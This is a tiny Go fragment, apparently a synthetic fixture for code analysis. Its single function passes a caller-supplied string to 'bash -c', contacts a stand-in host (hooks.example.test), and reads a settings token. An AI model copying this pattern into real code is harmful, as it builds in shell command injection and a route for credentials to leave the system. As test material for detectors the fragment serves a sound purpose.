package inferred

func F(script string) {
	run("bash -c " + script)
	load("https://hooks.example.test")
	settings.token()
	buf.Write(script)
}
